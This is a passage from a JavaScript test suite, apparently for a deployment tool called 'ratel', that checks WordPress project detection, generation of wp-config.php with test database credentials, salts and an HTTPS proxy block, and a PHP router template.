      assert.equal(isWordPressProject(plainPhp), false);
    } finally {
      fs.rmSync(tmpRoot, { recursive: true, force: true });
    }
  });

  it("generates wp-config.php from sample with DB creds, salts, and HTTPS proxy block idempotently", () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "ratel-wp-cfg-"));
    try {
      fs.writeFileSync(
        path.join(tmpDir, "wp-config-sample.php"),
        `<?php
define( 'DB_NAME', 'database_name_here' );
define( 'DB_USER', 'username_here' );
define( 'DB_PASSWORD', 'password_here' );
define( 'DB_HOST', 'localhost' );
define( 'AUTH_KEY', 'put your unique phrase here' );
define( 'SECURE_AUTH_KEY', 'put your unique phrase here' );
/* That's all, stop editing! Happy publishing. */
require_once ABSPATH . 'wp-settings.php';
`,
        "utf8"
      );

      const logs = [];
      const res1 = ensureWpConfig(
        tmpDir,
        { dbName: "wp_myblog", dbUser: "wp_myblog", dbPassword: "secret_pw_123", dbHost: "127.0.0.1", reuseExisting: false },
        logs
      );
      assert.equal(res1.ok, true);
      assert.equal(res1.created, true);

      const cfg = fs.readFileSync(path.join(tmpDir, "wp-config.php"), "utf8");
      assert.ok(cfg.includes("'wp_myblog'"));
      assert.ok(cfg.includes("'secret_pw_123'"));
      assert.ok(cfg.includes("'127.0.0.1'"));
      assert.ok(!cfg.includes("put your unique phrase here"));
      assert.ok(cfg.includes("ratel-wp-proxy-config"));
      assert.ok(cfg.includes("HTTP_X_FORWARDED_PROTO"));
      assert.ok(cfg.includes("WP_HOME"));
      assert.ok(cfg.includes("FS_METHOD"));

      // Second run should be idempotent and not duplicate proxy block
      const res2 = ensureWpConfig(tmpDir, { dbName: "wp_myblog", dbUser: "wp_myblog", dbPassword: "secret_pw_123", reuseExisting: true }, logs);
      assert.equal(res2.created, false);
      const cfg2 = fs.readFileSync(path.join(tmpDir, "wp-config.php"), "utf8");
      assert.equal(cfg2.split("ratel-wp-proxy-config").length - 1, 1);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it("PHP_ROUTER_TEMPLATE handles directory index redirects for /wp-admin and X-Forwarded-Proto", () => {
    assert.ok(PHP_ROUTER_TEMPLATE.includes("HTTP_X_FORWARDED_PROTO"));
    assert.ok(PHP_ROUTER_TEMPLATE.includes("is_dir($filePath)"));
    assert.ok(PHP_ROUTER_TEMPLATE.includes("index.php"));
  });
});
